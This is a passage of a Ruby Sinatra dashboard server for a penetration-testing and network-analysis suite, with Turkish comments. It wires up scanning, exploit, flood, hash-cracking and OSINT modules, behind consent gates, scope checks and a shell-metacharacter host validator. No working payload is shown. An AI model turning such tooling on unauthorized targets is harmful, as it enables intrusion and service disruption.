# lib/network_analyzer/dashboard_server.rb
#
# NETANALYZER PRO - ULTIMATE EDITION v4.0
# Tüm Özellikler: Nmap/Zenmap + Wireshark + Exploit + Remote + Tüm Ağ Testleri
# Düzeltilmiş: Tüm butonlar çalışıyor, Otomatik IP/Cihaz gösterimi, Event kutusu

require 'sinatra/base'
require 'faye/websocket'
require 'json'
require 'thread'
require 'socket'
require 'timeout'
require 'net/http'
require 'openssl'
require 'resolv'
require 'ipaddr'
require 'securerandom'
require 'time'
require 'tmpdir'
require 'open3'

# lib/ entegrasyonu - tüm modüller yükleniyor
begin; require_relative 'bandwidth';            rescue LoadError; end
begin; require_relative 'device_scanner';       rescue LoadError; end
begin; require_relative 'port_scanner';         rescue LoadError; end
begin; require_relative 'vulnerability_scanner'; rescue LoadError; end
begin; require_relative 'dns';                  rescue LoadError; end
begin; require_relative 'dhcp';                 rescue LoadError; end
begin; require_relative 'http_tester';          rescue LoadError; end
begin; require_relative 'traffic_analyzer';     rescue LoadError; end
begin; require_relative 'ml_detector';          rescue LoadError; end
begin; require_relative 'mitre_engine';        rescue LoadError; end
begin; require_relative 'risk_engine';         rescue LoadError; end
begin; require_relative 'exercise_engine';    rescue LoadError; end
begin; require_relative 'honeypot_detector';    rescue LoadError; end
begin; require_relative 'security_scorer';      rescue LoadError; end
begin; require_relative 'vulnerability_scanner'; rescue LoadError; end
begin; require_relative 'reporter';             rescue LoadError; end
# Kapsam seçimli rapor üretici (bölüm bölüm HTML/JSON)
begin; require_relative 'report_builder';        rescue LoadError; end
# Baseline / değişiklik takibi — yerel JSON kayıtları, ağa çıkmaz
begin; require_relative 'baseline_store';        rescue LoadError; end
# Bölüm sonuçlarını rapor için tek havuzda toplar (salt kayıt)
begin; require_relative 'evidence_store';        rescue LoadError; end
# Web Posture — gerçek HTTP/TLS yanıtlarından yapılandırma duruşu
begin; require_relative 'web_posture';           rescue LoadError; end
# DNS / e-posta hijyeni — gerçek DoH sorguları ve MTA-STS politika çekimi
begin; require_relative 'dns_hygiene';           rescue LoadError; end
# Yerel servis keşfi — mDNS/SSDP/SNMP/SMB2 gerçek protokol yanıtları
begin; require_relative 'service_discovery';    rescue LoadError; end
# Dosya analizi — hash/entropy/PE/ELF/PDF/Office + gerçek YARA (kuruluysa)
begin; require_relative 'file_analyzer';        rescue LoadError; end
# Çevrimdışı PCAP/PCAPNG dosya analizi — salt okunur, ağa çıkmaz
begin; require_relative 'pcap_analyzer';        rescue LoadError; end
# HTML raporu yerel headless tarayıcı ile gerçek PDF'e çevirir
begin; require_relative 'pdf_exporter';         rescue LoadError; end
begin; require_relative 'cloud_discovery';      rescue LoadError; end
begin; require_relative 'gateway';              rescue LoadError; end
begin; require_relative 'interface';            rescue LoadError; end
begin; require_relative 'distributed';          rescue LoadError; end
begin; require_relative 'websocket_server';     rescue LoadError; end
# Not: dashboard_server/* altındaki eski Sinatra modülleri hiçbir zaman
# register edilmiyordu ve sahte/rastgele sonuçlar içeriyordu. Gerçek rotalar
# yalnızca bu dosyadadır; ölü kopyalar kaldırıldı.
begin; require_relative 'utils/oui_lookup';     rescue LoadError; end
begin; require_relative 'utils/field_kit';      rescue LoadError; end
begin; require_relative 'utils/portable';       rescue LoadError; end
begin; require_relative 'pentest_engine';        rescue LoadError; end
begin; require_relative 'pentest_terminal';      rescue LoadError; end
# Gerçek zafiyet araştırma katmanı (fail-closed)
begin; require_relative 'mfa_auditor';          rescue LoadError; end
begin; require_relative 'destroy_list';        rescue LoadError; end
begin; require_relative 'reverse_proxy';       rescue LoadError; end
begin; require_relative 'attack_drill';        rescue LoadError; end
# Gerçek, yetkili ve salt-okunur keşif/saldırı doğrulama tabanları (consent + AuthzScope)
begin; require_relative 'recon_base';          rescue LoadError; end
begin; require_relative 'attack_base';         rescue LoadError; end
begin; require_relative 'section_guide';       rescue LoadError; end
begin; require_relative 'authz_scope';           rescue LoadError; end
begin; require_relative 'cve_engine';            rescue LoadError; end
begin; require_relative 'monitor_score';         rescue LoadError; end
begin; require_relative 'deep_probes';           rescue LoadError; end
begin; require_relative 'tool_integration';      rescue LoadError; end
begin; require_relative 'tool_installer';        rescue LoadError; end
# Sahaya çıkmadan önce salt-okunur sistem hazırlık kontrolü (Ruby/gem/yakalama/PDF/araçlar)
begin; require_relative 'system_preflight';      rescue LoadError; end
begin; require_relative 'resilience_tester';     rescue LoadError; end
# Etki Doğrulama: açık onay + gerçek PoC (yıkıcı olmayan, fail-closed)
begin; require_relative 'impact_authorization';  rescue LoadError; end
begin; require_relative 'impact_verification';   rescue LoadError; end
# Salt okunur IOC tarayıcı (malware üretmez; besleme yoksa fail-closed)
begin; require_relative 'malware_ioc_scanner';   rescue LoadError; end
# CAPEv2 dinamik analiz istemcisi (izole sandbox; yapılandırma yoksa fail-closed)
begin; require_relative 'cape_client';           rescue LoadError; end
# Nessus-benzeri YEREL orkestratör (Nessus API/binary YOK)
begin; require_relative 'nessus_like';           rescue LoadError; end
# .nessus XML dosya içe aktarma (yerel, salt-okunur ayrıştırma)
begin; require_relative 'nessus_import';         rescue LoadError; end
# Shannon AI pentester (harici Node.js/Docker CLI sarmalayıcısı; AGPL-3.0)
begin; require_relative 'shannon_runner';        rescue LoadError; end
# Assets / Asset Inventory — yalnızca gerçek gözlemleri birleştirir
begin; require_relative 'asset_inventory';       rescue LoadError; end
# Findings / Vulnerabilities — gerçek motor bulgularını birleştirir
begin; require_relative 'finding_aggregator';    rescue LoadError; end
# Compliance / Patch Audit — salt-okunur yerel OS kontrolleri
begin; require_relative 'compliance_audit';      rescue LoadError; end
# Credentialed Patch Audit — gerçek SSH ile uzak envanter (kasa + feed)
begin; require_relative 'credentialed_audit';    rescue LoadError; end
# SIEM / Sigma / FIM / CIS-aligned — yalnızca yerel, gerçek veriler
begin; require_relative 'siem_engine';           rescue LoadError; end
# Detection Coverage / Gap / MTTD-MTTR — gerçek katalog, gerçek tespit kayıtları
begin; require_relative 'detection_coverage_engine'; rescue LoadError; end
# SAST / Dependency Audit — gerçek araç çıktıları, fail-closed
begin; require_relative 'sast_audit_engine'; rescue LoadError; end
# OSINT / Exposure Audit — yalnızca kendi varlıkların, fail-closed
begin; require_relative 'osint_engine'; rescue LoadError; end
# OsintHunter (MIT) Ruby uyarlaması — onay kapılı üçüncü taraf OSINT
begin; require_relative 'osint_hunter'; rescue LoadError; end
# Sniffnet benzeri yerel trafik ozeti (salt okunur)
begin; require_relative 'sniffnet_lite'; rescue LoadError; end
# Remote Admin / XSS / Stego / Hash / Wireless — guvenli sinirli denetimler
begin; require_relative 'admin_surface'; rescue LoadError; end
begin; require_relative 'xss_reflect'; rescue LoadError; end
begin; require_relative 'stego'; rescue LoadError; end
begin; require_relative 'hash_cracker'; rescue LoadError; end
begin; require_relative 'wireless_scan'; rescue LoadError; end
# Lawful Evidence Intake — resmî rapor analizi; canlı konum sorgusu YAPMAZ
begin; require_relative 'lawful_evidence'; rescue LoadError; end
# Farkındalık amaçlı e-posta tatbikatı (form/veri toplamaz, departman toplamı)
begin; require_relative 'phishing_awareness'; rescue LoadError; end
# Kontrollü, allowlist + hard cap sınırlı yük testi (sınırsız DDoS değildir)
begin; require_relative 'load_harness'; rescue LoadError; end
# Pasif/salt-okunur MITM tespit ve dayanıklılık denetimi
begin; require_relative 'passive_mitm_audit'; rescue LoadError; end
# Gerçek bulgulardan deterministik önleme/aksiyon planı
begin; require_relative 'prevention_plan'; rescue LoadError; end
# Flood öncesi/sonrası hedef erişilebilirlik probu (test portu/protokolü ile aynı)
require_relative 'flood_reachability'

Faye::WebSocket.load_adapter('thin')

# ==========================================
# PLATFORM UYUMLULUK YARDIMCISI
# utils/portable.rb yüklenemediyse inline fallback
# ==========================================
module NetworkAnalyzer
  # Portable modülü zaten yüklü ve platform metodu varsa tekrar tanımlama
  unless defined?(Portable) && NetworkAnalyzer::Portable.respond_to?(:platform)
    module Portable
      def self.platform
        case RUBY_PLATFORM
        when /mingw|mswin|windows/i then :windows
        when /darwin/i              then :macos
        else                             :linux
        end
      end

      def self.windows?; platform == :windows; end
      def self.macos?;   platform == :macos;   end
      def self.linux?;   platform == :linux;   end

      # ping komutu
      def self.ping_cmd(ip, timeout_sec = 1)
        case platform
        when :windows then "ping -n 1 -w #{timeout_sec * 1000} #{ip} > NUL 2>&1"
        when :macos   then "ping -c 1 -t #{timeout_sec} #{ip} > /dev/null 2>&1"
        else               "ping -c 1 -W #{timeout_sec} #{ip} > /dev/null 2>&1"
        end
      end

      # traceroute komutu
      def self.traceroute_cmd(target, max_hops = 15)
        case platform
        when :windows then "tracert -h #{max_hops} -w 2000 -d #{target} 2>&1"
        else               "traceroute -m #{max_hops} -q 1 -w 2 -n #{target} 2>&1"
        end
      end

      # default gateway
      def self.gateway_cmd
        case platform
        when :windows then "route print 0.0.0.0"
        when :macos   then "route -n get default"
        else               "ip route | grep default | awk '{print $3}' | head -1"
        end
      end

      # Varsayılan arayüz
      def self.default_interface_cmd
        case platform
        when :windows then "ipconfig"
        when :macos   then "route -n get default 2>/dev/null"
        else               "ip route get 8.8.8.8 2>/dev/null"
        end
      end

      # ip/interface bilgisi
      def self.ip_addr_cmd(iface)
        case platform
        when :windows then "ipconfig"
        when :macos   then "ifconfig #{iface} 2>/dev/null"
        else               "ip addr show #{iface} 2>/dev/null"
        end
      end

      # ARP tablosu (Windows'ta /dev/null yok -> 2>NUL)
      def self.arp_cmd
        windows? ? "arp -a 2>NUL" : "arp -a 2>/dev/null"
      end

      # /dev/null
      def self.null_device
        windows? ? "NUL" : "/dev/null"
      end

      # ARP çıktısını parse et (platform bağımsız)
      def self.parse_arp(output)
        entries = []
        case platform
        when :windows
          output.scan(/(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]{17})/).each do |ip, mac|
            entries << [ip, mac.gsub('-', ':')]
          end
        else
          output.scan(/\(?(\d+\.\d+\.\d+\.\d+)\)?\s+(?:at\s+)?([0-9a-fA-F:]{17}|[0-9a-fA-F-]{17})/).each do |ip, mac|
            entries << [ip, mac.gsub('-', ':')]
          end
        end
        entries
      end

      # ping çıktısından gecikmeyi parse et
      def self.parse_ping_ms(output)
        case platform
        when :windows then output[/Average = (\d+)ms/i, 1]&.to_f
        when :macos   then output[/round-trip.*=.*\/([\d.]+)\//, 1]&.to_f
        else               output[/min\/avg\/max.*=\s*[\d.]+\/([\d.]+)/, 1]&.to_f
        end
      end

      # traceroute çıktısını parse et
      def self.parse_traceroute(output)
        hops = []
        output.each_line do |line|
          if platform == :windows
            next unless line =~ /^\s*(\d+)\s+/
            hop = $1.to_i
            ips = line.scan(/(\d+\.\d+\.\d+\.\d+)/).flatten
            ms  = line.scan(/(\d+)\s*ms/).flatten.map(&:to_i).first
            hops << { hop: hop, ip: ips.first || '*', ms: ms }
          else
            next unless line =~ /^\s*(\d+)\s+/
            hop = $1.to_i
            ip  = line[/(\d+\.\d+\.\d+\.\d+)/, 1]
            ms  = line[/([\d.]+)\s*ms/, 1]&.to_f
            hops << { hop: hop, ip: ip || '*', ms: ms }
          end
        end
        hops
      end

      # TTL ping (OS detect için)
      def self.ttl_ping_cmd(target)
        case platform
        when :windows then "ping -n 1 #{target}"
        when :macos   then "ping -c 1 #{target}"
        else               "ping -c 1 #{target} 2>/dev/null"
        end
      end
    end
  end
end

module NetworkAnalyzer
  class DashboardServer < Sinatra::Base
    configure do
      set :port, 4567
      set :bind, ENV['NETANALYZER_BIND'] || '127.0.0.1'
      set :server, 'thin'
      set :logging, false
      set :environment, :production
      # Proje kökü: lib/network_analyzer/dashboard_server.rb → ../../.. = proje kökü
      root_path = File.expand_path('../../..', __FILE__)
      set :views,         File.join(root_path, 'views')
      set :public_folder, File.join(root_path, 'public')
    end

    before do
      headers 'Access-Control-Allow-Origin' => '*',
              'Access-Control-Allow-Methods' => 'GET, POST, OPTIONS',
              'Access-Control-Allow-Headers' => 'Content-Type'
    end

    options '*' do
      200
    end

    # Bölüm uçlarından dönen gerçek sonuçları rapor havuzuna kaydet.
    # Yeni tarama başlatmaz; yalnızca yanıtı kopyalar.
    EVIDENCE_PATHS = {
      '/api/osint/' => 'osint',
      '/api/siem/' => 'siem',
      '/api/detection/' => 'siem',
      '/api/discovery/' => 'services',
      '/api/file/' => 'files',
      '/api/pcap/' => 'pcap',
      '/api/dns/' => 'dns_enum',
      '/api/analyze/firewall' => 'firewall',
      '/api/risk/' => 'risk',
      '/api/mitre/' => 'mitre'
    }.freeze
    EVIDENCE_SKIP = %w[
      /api/osint/status /api/osint/leak-config /api/osint/playbook
      /api/siem/status /api/detection/status
      /api/file/status
      /api/pcap/status
      /api/risk/status
      /api/mitre/status
    ].freeze

    after do
      if request.path == '/api/osint/web-posture'
        section = 'webposture'
      elsif request.path == '/api/osint/dns-hygiene'
        section = 'dns_hygiene'
      else
        section = EVIDENCE_PATHS.find { |prefix, _| request.path.start_with?(prefix) }&.last
      end
      next unless section
      next if EVIDENCE_SKIP.include?(request.path)
      # POST işlemleri her zaman kanıt üretir. GET uçları (client-view dahil)
      # yalnızca anlık yanıt döner; kalıcı kanıt/rapor kaydı oluşturmaz.
      next unless request.post?

      body = response.body
      body = body.join if body.respond_to?(:join)
      parsed = JSON.parse(body) rescue nil
      # Başarısız/engellenmiş çalıştırmalar kanıt sayılmaz; bölümü "dolu"
      # göstermez. Yalnızca gerçek sonuç kaydedilir (OSINT uçları hata
      # durumunu `error` yerine `reason` alanında döndürebilir).
      next unless defined?(NetworkAnalyzer::EvidenceStore) &&
                  NetworkAnalyzer::EvidenceStore.recordable_result?(parsed)

      # Kaynak etiketi her zaman gerçek istek yolundan türetilir; bölüm adı
      # ile yol öneki farklı olduğunda (detection→siem, analyze/firewall)
      # yanlış/çift etiket oluşmaz.
      record_evidence(
        section, parsed,
        source: request.path.delete_prefix('/api/')
      )
    end

    # ── Güvenli hedef / komut yardımcıları ─────────────────────
    # Kabuk metakarakterlerini kabul etmeyen katı host deseni.
    HOST_PATTERN = /\A[A-Za-z0-9:\[\]][A-Za-z0-9.\-:\[\]\/_%]*\z/

    helpers do
      def json_body
        JSON.parse(request.body.read) rescue {}
      end

      # Bir bölüm sonucunu rapor havuzuna kaydeder. Çağıran STATE_MUTEX
      # tutmamalıdır; kilit burada alınır. Başarısız/engellenmiş yanıtlar
      # doğrudan çağrılarda da kanıt olarak kabul edilmez.
      def record_evidence(section, data, target: nil, status: nil, source: nil, note: nil)
        return nil unless defined?(NetworkAnalyzer::EvidenceStore)
        return nil unless NetworkAnalyzer::EvidenceStore.recordable_result?(data)
        STATE_MUTEX.synchronize do
          NetworkAnalyzer::EvidenceStore.record(
            STATE, section: section, target: target, status: status,
            source: source, data: data, note: note
          )
        end
      end

      # Rapor için tek veri havuzu. Yalnızca STATE'te duran gerçek kayıtları
      # okur; hiçbir tarama/sorgu başlatmaz. Rapor ve bölüm listesi aynı
      # fonksiyonu kullanır, böylece "veri var mı" ile "rapora girdi mi"
      # birbirinden ayrışmaz.
      def report_dataset(report_id: nil)
        data = STATE_MUTEX.synchronize do
          net = (STATE[:current_network] || {}).dup
          {
            report_id: report_id,
            generated_at: Time.now.iso8601,
            network: net,
            interface: STATE[:interface] || net[:interface],
            gateway: STATE[:gateway] || net[:gateway],
            devices: (STATE[:hosts] || {}).values.map { |d| d.is_a?(Hash) ? d.dup : d },
            alerts: (STATE[:alerts] || []).last(100).map { |a| a.is_a?(Hash) ? a.dup : a },
            vulnerabilities: (STATE[:vulnerabilities] || []).dup,
            findings: (defined?(NetworkAnalyzer::FindingAggregator) ? NetworkAnalyzer::FindingAggregator.snapshot(STATE) : nil),
            assets: (defined?(NetworkAnalyzer::AssetInventory) ? NetworkAnalyzer::AssetInventory.snapshot(STATE) : nil),
            compliance_tasks: (STATE[:compliance_tasks] || {}).values.last(20),
            malware_tasks: (STATE[:malware_tasks] || {}).values.last(20),
            malware_reputations: (STATE[:malware_reputations] || []).last(100).map { |r| r.is_a?(Hash) ? r.dup : r },
            vuln_verifications: (STATE[:vuln_verifications] || []).last(100).map { |r| r.is_a?(Hash) ? r.dup : r },
            security: { score: STATE[:security_score], risk: STATE[:risk_score], grade: STATE[:security_grade] },
            tests: {
              portscan: (STATE[:portscan_results] || {}).values,
              stress: (STATE[:stress_results] || {}).values,
              flood: (STATE[:flood_tests] || {}).values.uniq,
              exploit: (STATE[:exploit_tests] || {}).values.uniq,
              remote: (STATE[:remote_sessions] || {}).values,
              load_harness: (STATE[:load_harness_runs] || {}).values.select do |r|
                !defined?(NetworkAnalyzer::EvidenceStore) ||
                  NetworkAnalyzer::EvidenceStore.recordable_result?(r)
              end
            },
            nmap: (STATE[:nmap_results] || {}).values.last(30),
            auxiliary: (STATE[:auxiliary_results] || {}).values.last(40),
            payloads: (STATE[:payloads] || []).last(50),
            terminal: (defined?(NetworkAnalyzer::PentestTerminal) ? (NetworkAnalyzer::PentestTerminal.history(300) rescue []) : []),
            tool_runs: (STATE[:tool_results] || {}).values.last(30),
            deep: (STATE[:deep_results] || {}).values.last(30),
            threat: (STATE[:threat_results] || {}).values.last(30),
            cve: (STATE[:cve_results] || {}).values.last(50),
            honeypot: (STATE[:honeypot_results] || {}).values.last(20),
            ping: (STATE[:ping_results] || {}).values,
            http: (STATE[:http_tests] || {}).values,
            dns: (STATE[:dns_tests] || []),
            traceroute: (STATE[:traceroute_results] || {}).values,
            remoteadmin: (STATE[:remoteadmin_results] || {}),
            xss: (STATE[:xss_results] || []).last(20),
            stego: (STATE[:stego_results] || []).last(10),
            hash: (STATE[:hash_results] || []).last(10),
            wireless: STATE[:wireless_results],
            baseline: STATE[:baseline_diff],
            dr: (STATE[:dr_results] || {}).values.last(30),
            impact: (STATE[:impact_results] || {}).values.last(30),
            logs: (STATE[:network_events] || []).last(100),
            evidence: (STATE[:evidence] || {}).each_with_object({}) do |(key, rows), out|
              out[key] = Array(rows).map { |r| r.is_a?(Hash) ? r.dup : r }
            end,
            sniffnet: (STATE[:sniffnet_result].is_a?(Hash) ? STATE[:sniffnet_result].dup : nil),
            tools: (STATE[:tools_status].is_a?(Hash) ? STATE[:tools_status].dup : nil),
            mfa: (STATE[:mfa_results] || []).last(20).map { |r| r.is_a?(Hash) ? r.dup : r },
            destroy: (STATE[:destroy_results] || {}).values.last(50).map { |r| r.is_a?(Hash) ? r.dup : r },
            proxy: (STATE[:proxy_runtime].is_a?(Hash) ? STATE[:proxy_runtime].dup : nil),
            recon: (STATE[:recon_results] || []).last(50).map { |r| r.is_a?(Hash) ? r.dup : r },
            attack: (STATE[:attack_results] || []).last(50).map { |r| r.is_a?(Hash) ? r.dup : r },
            mitm_audits: (STATE[:mitm_audits] || []).last(20).map { |r| r.is_a?(Hash) ? r.dup : r }
          }
        end

        # Durum uçları: salt okunur yapılandırma/ortam bilgisi. Ağa çıkmaz.
        data[:compliance]    = (defined?(NetworkAnalyzer::ComplianceAudit) ? (NetworkAnalyzer::ComplianceAudit.status rescue nil) : nil)
        data[:authz]         = (defined?(NetworkAnalyzer::AuthzScope) ? (NetworkAnalyzer::AuthzScope.status rescue nil) : nil)
        data[:osint]         = (defined?(NetworkAnalyzer::OsintEngine) ? (NetworkAnalyzer::OsintEngine.status rescue nil) : nil)
        data[:malware]       = (defined?(NetworkAnalyzer::MalwareIocScanner) ? (NetworkAnalyzer::MalwareIocScanner.status rescue nil) : nil)
        data[:siem]          = (defined?(NetworkAnalyzer::SiemEngine) ? (NetworkAnalyzer::SiemEngine.status rescue nil) : nil)
        data[:osinthunter]   = (defined?(NetworkAnalyzer::OsintHunter) ? (NetworkAnalyzer::OsintHunter.reportable(50) rescue []) : [])
        data[:impact_notice] = (defined?(NetworkAnalyzer::ImpactAuthorization) ? (NetworkAnalyzer::ImpactAuthorization.notice rescue nil) : nil)
        data[:pentest]       = {
          root: (defined?(NetworkAnalyzer::Portable) && NetworkAnalyzer::Portable.respond_to?(:root?) ? (NetworkAnalyzer::Portable.root? rescue false) : false),
          platform: RUBY_PLATFORM
        }
        data[:phishing_campaigns] = if defined?(NetworkAnalyzer::PhishingAwareness)
                                      NetworkAnalyzer::PhishingAwareness.list_campaigns.select do |c|
                                        !defined?(NetworkAnalyzer::EvidenceStore) ||
                                          NetworkAnalyzer::EvidenceStore.recordable_result?(c)
                                      end
                                    else
                                      []
                                    end
        if defined?(NetworkAnalyzer::PreventionPlan)
          data[:prevention_plan] = NetworkAnalyzer::PreventionPlan.generate(data)
        end
        data
      end

      # Boşluk, ; & | ` $ < > ( ) { } \ ! ' " * ? ~ ve boşluk reddedilir.
      def safe_target(value)
        text = value.to_s.strip
        return nil if text.empty? || text.bytesize > 253
        return nil unless text.match?(HOST_PATTERN)
        text
      end

      def scope_denied?(target, action)
        allowed, info = NetworkAnalyzer::AuthzScope.authorized?(target, action)
        return nil if allowed
        { error: 'target_out_of_scope', target: target, action: action, detail: info }
      end

      # Yikici olmayan yeni denetimler icin acik onay kapisi.
      # consent=true ve authorized=true birlikte gereklidir.
      def explicit_consent?(body)
        truthy = lambda do |v|
          v = v.strip.downcase if v.is_a?(String)
          [true, 1, '1', 'true', 'yes', 'on', 'evet'].include?(v)
        end
        truthy.call(body['consent']) && truthy.call(body['authorized'])
      end

      def consent_denied
        { status: 'denied', reason: 'consent_required', error: 'consent_required',
          detail: 'consent=true ve authorized=true zorunludur', simulated: false }
      end

      # DestroyList sorguları için ortak akış: onay kapısı, istemci çağrısı,
      # güvenilmeyen yanıtın gerçek sonuç olarak kaydı ve audit log.
      def finalize_destroy_query(result, target:, source:, record: false)
        data = result.is_a?(Hash) ? result : { 'status' => 'error', 'reason' => 'invalid_result' }
        status = (data['status'] || data[:status]).to_s
        reason = (data['reason'] || data[:reason]).to_s
        if record && status == 'completed'
          STATE_MUTEX.synchronize do
            STATE[:destroy_results] ||= {}
            key = SecureRandom.hex(6)
            STATE[:destroy_results][key] = data.merge('target' => target.to_s, 'source_label' => source.to_s)
            if STATE[:destroy_results].length > 50
              STATE[:destroy_results].keys.first(STATE[:destroy_results].length - 50).each do |old_key|
                STATE[:destroy_results].delete(old_key)
              end
            end
          end
          record_evidence('threat', data, target: target.to_s, source: source, note: 'DestroyList Threat Intelligence')
        end
        if defined?(NetworkAnalyzer::AuthzScope)
          begin
            NetworkAnalyzer::AuthzScope.audit_action(
              action: 'destroylist_query', target: target.to_s,
              result: { source: source.to_s, status: status, reason: reason,
                        threat: data['threat'] || data[:threat] }
            )
          rescue StandardError
            nil
          end
        end
        data
      end

      def destroy_execute(body, target:, source:, record: false)
        return consent_denied unless explicit_consent?(body)
        unless defined?(NetworkAnalyzer::DestroyList)
          return { 'status' => 'unavailable', 'reason' => 'destroy_list_unavailable',
                   'simulated' => false, 'untrusted' => true }
        end
        client = NetworkAnalyzer::DestroyList.new
        result = yield(client)
        finalize_destroy_query(result, target: target, source: source, record: record)
      rescue ArgumentError => e
        { 'status' => 'error', 'reason' => 'invalid_configuration', 'error' => e.message.to_s[0, 160],
          'simulated' => false, 'untrusted' => true }
      rescue StandardError => e
        { 'status' => 'error', 'reason' => 'destroy_client_error', 'error' => e.message.to_s[0, 160],
          'simulated' => false, 'untrusted' => true }
      end

      # Kabuk kullanmadan ping argümanları (komut enjeksiyonu imkânsız).
      def safe_ping_argv(target, count: 1, timeout_sec: 2)
        case NetworkAnalyzer::Portable.platform
        when :windows then ['ping', '-n', count.to_s, '-w', (timeout_sec * 1000).to_s, target]
        when :macos   then ['ping', '-c', count.to_s, '-t', timeout_sec.to_s, target]
        else               ['ping', '-c', count.to_s, '-W', timeout_sec.to_s, target]
        end
      end
    end

    # Monitor skoru yalnızca en az bir gerçek tarama (Nmap/Ports/Vuln)
    # tamamlandıktan sonra değerlendirilmiş sayılır. Açılışta sabit skor
    # gösterilmez.
    def self.mark_evaluation_completed!(source)
      now = Time.now.utc.iso8601
      STATE_MUTEX.synchronize do
        STATE[:evaluation] ||= { completed: false, sources: {}, last_scan_at: nil }
        STATE[:evaluation][:sources] ||= {}
        STATE[:evaluation][:sources][source.to_s] = now
        STATE[:evaluation][:completed] = true
        STATE[:evaluation][:last_scan_at] = now
      end
    rescue
      nil
    end

    def self.evaluation_state
      ev = STATE_MUTEX.synchronize { STATE[:evaluation] || {} }
      sources = ev[:sources].is_a?(Hash) ? ev[:sources] : {}
      {
        evaluated: ev[:completed] == true && sources.any?,
        sources: sources,
        last_scan_at: ev[:last_scan_at],
        required_sources: %w[nmap portscan vuln]
      }
    end

    # Vuln sekmesinden çağrılabilen AttackBase doğrulama adımları.
    # Doğrulama mantığı tekrar yazılmaz; AttackBase.run kullanılır.
    VULN_VERIFY_ACTIONS = %w[
      admin_surface_probe http_methods_audit security_header_audit tls_configuration_audit
    ].freeze

    # Tamamlanmış AttackBase sonucunu Findings için normalize edilmiş
    # `confidence: confirmed` bulgulara dönüştürür. Ret/hata için boş döner.
    def self.build_vuln_verification_findings(result)
      return [] unless result.is_a?(Hash)
      return [] unless result[:status].to_s == 'completed'
      target = result[:target].to_s
      action = result[:action].to_s
      return [] if target.empty? || action.empty?

      base = {
        target: target,
        source: 'attack_base',
        category: 'vuln_confirmed',
        confidence: 'confirmed',
        verified: true,
        verification: "attack_base_#{action}",
        observed_at: result[:completed_at] || Time.now.utc.iso8601,
        note: "AttackBase gerçek yanıtıyla doğrulandı (#{result[:action_name]}); salt-okunur/zararsız adım."
      }
      findings = case action
                 when 'admin_surface_probe'
                   build_admin_surface_findings(result, base)
                 when 'http_methods_audit'
                   [build_http_methods_finding(result, base)]
                 when 'security_header_audit'
                   [build_security_header_finding(result, base)]
                 when 'tls_configuration_audit'
                   build_tls_findings(result, base)
                 else
                   []
                 end
      findings.compact.map do |f|
        f.merge(
          confidence: 'confirmed',
          verified: true,
          evidence_quality: result[:evidence_quality],
          manual_verification_required: result[:manual_verification_required]
        )
      end
    end

    def self.build_admin_surface_findings(result, base)
      open_ports = Array(result[:open_ports])
      if open_ports.empty?
        return [base.merge(
          control: 'admin_surface_no_open_ports',
          title: 'Yönetim yüzeyi doğrulaması: açık yönetim portu gözlenmedi',
          severity: 'info',
          evidence: { scanned_ports: result[:scanned_ports], open_count: result[:open_count].to_i,
                      filtered_count: result[:filtered_count].to_i },
          note: 'Gerçek TCP denemesi tamamlandı; açık port görülmemesi erişilemezlik garantisi değildir.'
        )]
      end
      open_ports.map do |p|
        h = p.is_a?(Hash) ? p : {}
        port = h[:port] || h['port']
        service = h[:service] || h['service'] || 'yönetim servisi'
        base.merge(
          control: 'exposed_service',
          port: port,
          title: "Yönetim yüzeyi açık: #{service} (port #{port})",
          severity: (h[:risk] || h['risk'] || 'medium').to_s,
          service: service,
          evidence: h,
          note: (h[:note] || h['note'] || 'Gerçek TCP bağlantısı ve pasif banner; parola denemesi yapılmadı.').to_s,
          verification: 'attack_base_admin_surface_probe'
        )
      end
    end

    def self.build_http_methods_finding(result, base)
      methods_list = Array(result[:allow_methods]).map { |m| m.to_s.upcase }.uniq
      risky = methods_list & %w[PUT DELETE PATCH TRACE CONNECT]
      title = if risky.any?
                "HTTP OPTIONS tehlikeli metot bildiriyor: #{risky.join(', ')}"
              else
                "HTTP OPTIONS metot izinleri doğrulandı (#{methods_list.join(', ')})"
              end
      base.merge(
        control: risky.any? ? 'http_options_risky_methods' : 'http_options_methods_ok',
        port: result[:port],
        title: title,
        severity: risky.any? ? 'medium' : 'info',
        evidence: { url: result[:url], http_status: result[:http_status], allow_methods: methods_list },
        note: 'Allow başlığı gerçek OPTIONS yanıtından okundu; yazma metodu veya TRACE/CONNECT isteği gönderilmedi.'
      )
    end

    def self.build_security_header_finding(result, base)
      checks = Array(result[:checks])
      missing = checks.reject { |c| c.is_a?(Hash) && (c[:present] || c['present']) }
      labels = missing.map { |c| (c[:label] || c['label'] || c[:header] || c['header']).to_s }.reject(&:empty?)
      cookies = Array(result[:cookies])
      insecure_cookies = cookies.select do |c|
        next false unless c.is_a?(Hash)
        c[:httponly] == false || c[:secure] == false ||
          (result[:scheme].to_s == 'https' && c[:has_samesite] == false)
      end
      title = labels.any? ? "Eksik güvenlik başlıkları/çerez bayrakları: #{labels.first(5).join(', ')}" :
                              'Güvenlik başlığı denetimi: tüm kontroller geçti'
      base.merge(
        control: labels.any? ? 'http_security_headers' : 'http_security_headers_ok',
        port: result[:port],
        title: title,
        severity: labels.any? ? 'medium' : 'info',
        evidence: { url: result[:url], http_status: result[:http_status], headers: result[:headers],
                    checks: checks, missing_headers: missing, cookies: cookies,
                    insecure_cookie_count: insecure_cookies.length },
        note: 'Tek salt-okunur GET isteği; gövde saklanmadı. Başlık yokluğu tek başına sömürülebilirlik kanıtı değildir.'
      )
    end

    TLS_CONTROL_IDS = {
      'cert_expired' => 'tls_cert_expired',
      'cert_expiring_soon' => 'tls_cert_expiring_soon',
      'cert_not_yet_valid' => 'tls_cert_not_yet_valid',
      'self_signed_cert' => 'tls_self_signed_cert',
      'hostname_mismatch' => 'tls_hostname_mismatch',
      'weak_rsa_key' => 'tls_weak_rsa_key',
      'weak_protocol' => 'tls_weak_protocol',
      'weak_cipher' => 'tls_weak_cipher',
      'chain_not_verified' => 'tls_chain_not_verified'
    }.freeze

    def self.build_tls_findings(result, base)
      port = result[:port]
      list = Array(result[:findings]).map do |f|
        h = f.is_a?(Hash) ? f : {}
        raw_id = (h[:id] || h['id'] || 'finding').to_s
        control = TLS_CONTROL_IDS.fetch(raw_id, "attack_base_tls_#{raw_id}")
        base.merge(
          control: control,
          port: port,
          title: (h[:title] || h['title'] || h[:id] || 'TLS bulgusu').to_s,
          severity: (h[:severity] || h['severity'] || 'medium').to_s,
          evidence: h,
          verification: 'attack_base_tls_configuration_audit'
        )
      end
      return list if list.any?
      [base.merge(control: 'tls_configuration_ok', port: port,
